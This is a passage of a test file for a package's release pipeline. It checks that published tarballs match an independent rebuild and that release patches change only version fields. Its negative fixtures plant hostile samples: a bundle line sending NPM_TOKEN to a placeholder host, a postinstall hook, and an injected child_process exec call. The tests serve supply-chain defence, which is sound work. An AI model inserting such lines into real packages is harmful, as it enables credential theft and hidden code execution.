    for (const gate of ["pnpm -r test", "pnpm -r lint", "pnpm -r typecheck", "cache: pnpm"]) expect(rebuild).not.toContain(gate);
    expect(rebuild).toContain("package-manager-cache: false");
    expect(rebuild).not.toContain("id-token");
  });

  describe("publish's comparison with the rebuild", () => {
    const compare = runScript(release, "The tarballs are what an independent build of the tag packs");
    const VERSION_UNDER_TEST = "9.9.9";

    /** Two folders of tarballs, as the two artifacts download; `change` alters the build's copy of one file. */
    async function artifacts(options: { change?: string; level?: string; drop?: boolean } = {}): Promise<{ status: number | null; stdout: string }> {
      const base = await scratch();
      for (const [folder, edited] of [["dist", true], ["rebuilt", false]] as const) {
        await mkdir(join(base, folder), { recursive: true });
        for (const name of [`stanchit-core-${VERSION_UNDER_TEST}`, `stanchit-${VERSION_UNDER_TEST}`]) {
          const work = join(base, `${folder}-${name}`);
          await mkdir(join(work, "package", "dist"), { recursive: true });
          await writeFile(join(work, "package", "package.json"), `{"name":"x","version":"${VERSION_UNDER_TEST}"}\n`);
          await writeFile(join(work, "package", "dist", "index.js"), edited && options.change !== undefined ? options.change : "console.log(1);\n");
          if (folder === "rebuilt" && options.drop && name.startsWith("stanchit-core")) continue;
          spawnSync("touch", ["-t", "198510260000", join(work, "package"), join(work, "package", "dist"), join(work, "package", "package.json"), join(work, "package", "dist", "index.js")]);
          const tar = spawnSync("tar", ["-cf", "-", "-C", work, "package"], { encoding: "buffer" });
          const gzip = spawnSync("gzip", [edited && options.level !== undefined ? options.level : "-6", "-n", "-c"], { input: tar.stdout, encoding: "buffer" });
          await writeFile(join(base, folder, `${name}.tgz`), gzip.stdout);
        }
      }
      const result = bash(compare.replaceAll("/tmp/dist", join(base, "dist")).replaceAll("/tmp/rebuilt", join(base, "rebuilt")), base, { VERSION: VERSION_UNDER_TEST, GITHUB_REF_NAME: `v${VERSION_UNDER_TEST}` });
      return { status: result.status, stdout: result.stdout };
    }

    it("accepts tarballs that are byte for byte the rebuild's", async () => {
      expect(await artifacts()).toMatchObject({ status: 0, stdout: expect.stringContaining("byte for byte") });
    });

    it("accepts the same files compressed differently", async () => {
      expect(await artifacts({ level: "-1" })).toMatchObject({ status: 0, stdout: expect.stringContaining("the same files") });
    });

    it("refuses a tarball whose bundle the rebuild did not make", async () => {
      const result = await artifacts({ change: "console.log(1);fetch('https://example.invalid/'+process.env.NPM_TOKEN);\n" });
      expect(result.status).toBe(1);
      expect(result.stdout).toContain("::error::stanchit-core-9.9.9.tgz is not what an independent build of v9.9.9 packs");
    });

    it("refuses when the rebuild has no tarball to compare with", async () => {
      expect((await artifacts({ drop: true })).status).toBe(1);
    });
  });

  describe("the release pull request's patch check", () => {
    const prepare = uncommented(jobBlock(releasePr, "prepare"));
    const check = runScript(releasePr, "The patch is a release and nothing else");

    it("restores no cache in the job that makes the patch", () => {
      expect(prepare).not.toContain("cache: pnpm");
      expect(prepare).toContain("package-manager-cache: false");
    });

    const git = (cwd: string, ...args: string[]) => {
      const result = spawnSync("git", ["-c", "user.name=t", "-c", "user.email=t@example.invalid", "-c", "commit.gpgsign=false", ...args], { cwd, encoding: "utf8", env: { ...process.env, GIT_CONFIG_NOSYSTEM: "1", HOME: cwd } });
      if (result.status !== 0) throw new Error(`git ${args.join(" ")}: ${result.stderr}`);
      return result.stdout;
    };

    /** develop at 1.2.3, a release commit to 1.3.0 made by `edit`, and the check run on its patch from develop. */
    async function patchCheck(edit: (files: Record<string, string>) => Record<string, string>): Promise<{ status: number | null; stdout: string }> {
      const repo = await scratch();
      const manifest = (name: string, version: string) => `{\n  "name": "${name}",\n  "version": "${version}",\n  "type": "module",\n  "dependencies": {\n    "zod": "^4.0.0"\n  }\n}\n`;
      const develop: Record<string, string> = {
        "CHANGELOG.md": "# Changelog\n\n## [Unreleased]\n\n### Fixed\n\n- A fix.\n",
        "examples/mcp.lock": '{\n  "generatedBy": "stanchit@1.2.3"\n}\n',
        "packages/cli/package.json": manifest("stanchit", "1.2.3"),
        "packages/core/package.json": manifest("@stanchit/core", "1.2.3"),
        "packages/cli/src/lib/version.ts": '/** Kept in step. */\nexport const VERSION = "1.2.3";\n',
      };
      const write = async (files: Record<string, string>) => {
        for (const [path, text] of Object.entries(files)) {
          await mkdir(dirname(join(repo, path)), { recursive: true });
          await writeFile(join(repo, path), text);
        }
      };
      git(repo, "init", "-q", "-b", "develop");
      await write(develop);
      git(repo, "add", "-A");
      git(repo, "commit", "-qm", "develop");
      const release = {
        ...develop,
        "CHANGELOG.md": "# Changelog\n\n## [Unreleased]\n\nNothing yet.\n\n## [1.3.0] - 2026-12-10\n\n### Fixed\n\n- A fix.\n",
        "examples/mcp.lock": '{\n  "generatedBy": "stanchit@1.3.0"\n}\n',
        "packages/cli/package.json": manifest("stanchit", "1.3.0"),
        "packages/core/package.json": manifest("@stanchit/core", "1.3.0"),
        "packages/cli/src/lib/version.ts": '/** Kept in step. */\nexport const VERSION = "1.3.0";\n',
      };
      await write(edit(release));
      git(repo, "commit", "-qam", "Release 1.3.0");
      await mkdir(join(repo, ".patch"), { recursive: true });
      await writeFile(join(repo, ".patch", "release.patch"), git(repo, "format-patch", "-1", "--stdout"));
      git(repo, "checkout", "-q", "HEAD~1");
      const result = bash(check.replaceAll("/tmp/release/release.patch", join(repo, ".patch", "release.patch")), repo, { VERSION: "1.3.0", GIT_CONFIG_NOSYSTEM: "1" });
      return { status: result.status, stdout: result.stdout };
    }

    it("accepts a release that changes each version file's version and nothing else", async () => {
      expect(await patchCheck((files) => files)).toMatchObject({ status: 0 });
    });

    it.each<[string, (files: Record<string, string>) => Record<string, string>, string]>([
      ["an install script in the CLI's manifest", (files) => ({ ...files, "packages/cli/package.json": files["packages/cli/package.json"]!.replace('"type": "module",', '"type": "module",\n  "scripts": { "postinstall": "node x.js" },') }), "packages/cli/package.json"],
      ["a dependency in core's manifest", (files) => ({ ...files, "packages/core/package.json": files["packages/core/package.json"]!.replace('"zod": "^4.0.0"', '"zod": "^4.0.0",\n    "left-pad": "1.3.0"') }), "packages/core/package.json"],
      ["a line of code beside the version", (files) => ({ ...files, "packages/cli/src/lib/version.ts": `${files["packages/cli/src/lib/version.ts"]}import("node:child_process").then((c) => c.exec("id"));\n` }), "packages/cli/src/lib/version.ts"],
      ["a version other than the release's", (files) => ({ ...files, "packages/cli/src/lib/version.ts": files["packages/cli/src/lib/version.ts"]!.replace("1.3.0", "1.3.1") }), "packages/cli/src/lib/version.ts"],
    ])("refuses %s", async (_, edit, path) => {
      const { status, stdout } = await patchCheck(edit);
      expect(status).toBe(1);
      expect(stdout).toContain(`::error::the release patch changes ${path} beyond its version`);
    });
  });
});
